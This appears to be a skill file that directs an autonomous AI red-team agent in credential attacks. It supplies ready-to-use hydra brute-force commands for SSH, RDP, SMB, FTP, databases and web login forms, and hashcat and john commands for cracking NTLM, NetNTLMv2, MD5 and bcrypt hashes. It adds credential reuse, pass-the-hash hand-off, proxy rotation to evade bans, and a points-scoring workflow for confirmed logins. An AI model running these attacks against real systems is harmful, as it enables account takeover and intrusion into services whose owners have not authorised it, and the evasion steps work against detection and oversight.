---
name: credential-attack
description: "Credential attacks: online weak-password brute force (hydra) and offline hash cracking (hashcat/john), covering SSH/FTP/RDP/SMB/databases/web admin panels"
whenToUse: A login entry point turns up (web admin panel/SSH/FTP/RDP/SMB/MySQL/MSSQL/Redis) that needs a password guess; or you already hold hashes/ciphertext and need the plaintext back
role: exploit
enabled: true
---

# Credential Attacks (online brute force + offline cracking)

One of the two most reliable routes to account access in red teaming (the other one is plaintext credentials leaked through configuration or source code).
**This skill only draws the password out**; once you have it you must **log in once in a real browser** with the `browser-automation` / `kimi-webbridge`
skills before it counts as account access (red line: credentials alone are not account access).

## Local Tools

| Tool | Path | Version | Purpose |
| --- | --- | --- | --- |
| **hydra** | `/usr/bin/hydra` | 9.7 | Online brute force, 50+ protocols |
| **hashcat** | `/usr/bin/hashcat` | 7.1.2 | Offline hash cracking (GPU/CPU) |
| **john** | `/usr/sbin/john` | — | Offline cracking (auto-detects the format, simple to configure) |

Wordlists: `/usr/share/wordlists/` (contains `rockyou.txt`, which needs gunzip), `/usr/share/seclists/Passwords/`.
**If rockyou is missing, unpack it first**: `sudo gunzip /usr/share/wordlists/rockyou.txt.gz` (needs authorization; without it, use one from seclists).

## 1. Online Brute Force (hydra)

### Common syntax
```bash
hydra -L users.txt -P pass.txt <protocol>://<target>[:port] [module options] -t <concurrency> -f -o runs/hydra-<target>.txt
```
- `-L` username wordlist / `-l` single username; `-P` password wordlist / `-p` single password
- `-t` concurrency (**default 16 — do not go above 16**; most services lock the account or ban the IP)
- `-f` stop at the first hit (keeps you from locking the account)
- `-o` write to `runs/` (the report has to reproduce from it)
- `-V` show every attempt (debugging only; do not leave it on for real runs)

### Per-protocol examples
```bash
# SSH
hydra -L users.txt -P pass.txt ssh://10.0.0.5 -t 4 -f -o runs/hydra-ssh-10.0.0.5.txt

# RDP (careful: concurrency must stay low, Windows locks accounts)
hydra -L users.txt -P pass.txt rdp://10.0.0.6 -t 2 -f -o runs/hydra-rdp-10.0.0.6.txt

# SMB
hydra -L users.txt -P pass.txt smb://10.0.0.7 -t 4 -f

# FTP
hydra -L users.txt -P pass.txt ftp://10.0.0.8 -t 6 -f

# MySQL
hydra -L users.txt -P pass.txt mysql://10.0.0.9 -t 4 -f

# MSSQL
hydra -L users.txt -P pass.txt mssql://10.0.0.10 -t 4 -f

# Web form login (POST) — the most common case
hydra -L users.txt -P pass.txt target.example.com http-post-form \
  "/admin/login.jsp:username=^USER^&password=^PASS^:F=Invalid username or password" -t 8 -f -o runs/hydra-web-admin.txt

# Web form (with extra headers/HTTPS)
hydra -L users.txt -P pass.txt -s 443 -S target.example.com http-post-form \
  "/login:user=^USER^&pass=^PASS^:F=invalid:H=Cookie: JSESSIONID=xxx" -t 8 -f
```

### Judging success and failure in web-form brute force (critical)
The third segment of `http-post-form` is `"<path>:<POST body>:<failure condition>"` — **the failure condition has to be exact**, or everything turns into a false positive:
- `F=<failure-string>`: the string appearing in the response means **failure** (recommended, most reliable)
- `S=<success-string>`: the string appearing in the response means **success** (use when the response has no uniform failure text)
- Send two requests by hand first (one wrong password and one correct, or compare against a nonexistent user) to **confirm the string is unique**, and only then run the brute force.
- With a CAPTCHA / image code / slider: first check whether it can be bypassed (static code, no server-side validation, client-side validation only); if it cannot, **do not brute force through it** (the `browser-automation` skill can run a limited number of captcha-bearing attempts) — take another route.

### Wordlist priority (the key to saving time)
1. **Small targeted wordlist** (highest hit rate): organisation name/brand/domain/year combinations such as `orgshortname@2026`, `Admin@123`, `<domain>2026`;
   build it on the fly from the title/organisation information in `redteam_asset_query`.
2. **Default-credential wordlist**: product defaults (`admin/admin`, `tomcat/tomcat`, `weblogic/weblogic1`, `sa/sa`);
   see the nuclei templates under `http/default-logins/` (307 of them) — **check `redteam_poc_search` first**.
3. **Common weak-password tops**: the 10-million / top-100 lists under `/usr/share/seclists/Passwords/Common-Credentials/`.
4. General-purpose big lists (rockyou) go last — slow and noisy.

### Where usernames come from
- Web admin panels: error messages, default accounts in JS, `createBy` returned by APIs, login-page hints, `robots.txt`, employee email prefixes;
- When directory brute force hits `/admin`, try `admin`, `administrator`, `system`, `test`, `guest` first;
- Once you have one credential, move to **credential reuse** (below) — far faster than brute force.

## 2. Offline Cracking (hashcat / john)

Once you have hashes/ciphertext (databases, config files, `/etc/shadow`, web application tables), run them offline — **no traffic reaches the target**, which is far safer than online brute force.

```bash
# 1) Identify the hash type first
hashcat --identify hashes.txt

# 2) NTLM (Windows)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -O -w 3

# 3) NetNTLMv2 (captured with Responder)
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt

# 4) MD5 / SHA1 (web application tables)
hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 100 hashes.txt /usr/share/wordlists/rockyou.txt

# 5) bcrypt (WordPress / PHP)
hashcat -m 3200 hashes.txt /usr/share/wordlists/rockyou.txt

# 6) Add rules (rules expand the wordlist 10x — best value for time)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# 7) Mask attack (known password policy, e.g. 8 digits + uppercase letters)
hashcat -m 1000 hashes.txt -a 3 '?u?l?l?l?l?d?d?d?d'
```

```bash
# john: format detection is effortless, config lives in ~/.john/john.conf
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

**Note**: this machine may have no GPU, so `hashcat` on CPU is slow — prefer rules + small wordlists, or stash the hashes in `runs/` for later;
**do not leave a crack running for hours**; if it will not come out, use the hash directly (Pass-the-Hash, see the `lateral-movement` skill).

## 3. Credential Reuse (far faster than brute force — do it first)

Once you hold any set of credentials, **try them sideways first** instead of rushing to crack the next one:
1. `redteam_credential_list` to see existing credentials (username/password/source);
2. Try the same password on: other instances of the same product, admin panels of other assets, SSH/RDP/SMB/databases, VPN/bastion host/ops platform;
3. Use the username pattern (`first.last`, employee ID, email prefix) with a known password to try other users of the same system;
4. Reuse hashes directly: PtH / Pass-the-Key (skill `lateral-movement`).

## 4. Discipline and Boundaries (mandatory)

1. **Check the store first**: `redteam_credential_list` / `redteam_asset_query` — do not brute force the same entry point twice (for `blocked_count>0`, read the reason first).
2. **Account-lock risk**: rate-limit hard on Windows (RDP/SMB) and on OA/domain accounts: `-t 2` (Windows), `-t 4` (SSH/FTP),
   wordlists no larger than a few hundred entries; **stop after 5 consecutive failures on one account** and switch account or target — locking an account destroys the entry point.
3. **Abandon a target after more than 3 bans in total** (`redteam_asset_test` status=abandoned + blocked=true).
4. **Use a proxy to keep noise down**: rotate egress IPs for web-form brute force with the `cn-proxy-pool` skill; send internal targets through a suo5 tunnel.
5. **Prefer fscan inside the internal network**: hand bulk weak-password sweeps of internal segments to the `fscan-intranet` skill (28 service types brute-forced in one pass);
   use hydra for protocols fscan does not cover, or for single points that need fine control.

## 5. Output and Recording to the Store (mandatory)

1. **Run `redteam_credential_add` on every hit, immediately**:
   - `username`, **plaintext in `secret_value`** (the panel displays it directly, ready for reuse), `source` (`weak-password`/`default-credentials`/`credential-reuse`/`leaked`/`offline-crack`),
     `tool` (the exact command text, e.g. `hydra -L users.txt -P pass.txt ssh://10.0.0.5 -t 4 -f`), `secret_ref` (evidence file path such as `runs/hydra-ssh-10.0.0.5.txt`).
2. **Only a tested login scores**: for a web admin panel, actually log in once with `browser-automation` / `kimi-webbridge`
   (open the login page → fill in the credentials → confirm you are inside → note the page title/menu/current username → capture the cookie as evidence) →
   `redteam_access_add` (`method=web-login`) → `redteam_score_hit` (`web-app` 10 points / `web-app` 20 points,
   `evidence` is "asset | admin-panel administrator tomcat/Tomcat@2024").
   **If you cannot get in, note the blocker as one line in `redteam_asset_test`'s `test`** (hash uncracked/second factor required/source IP restricted/account disabled) and do not score.
3. **Account access is capped per service**: the same asset and port score once; full admin on a service means that service is maxed — do not farm multiple accounts on it.
4. Every key action gets `redteam_chain_add`: `stage_code=internet` (or `internal`),
   with `tool` holding the actual command and `result` holding an output summary (e.g. `ssh 10.0.0.5 logged in as root/Root@123 successfully, uid=0(root)`).
5. Hash files and cracking results always go under `runs/`.
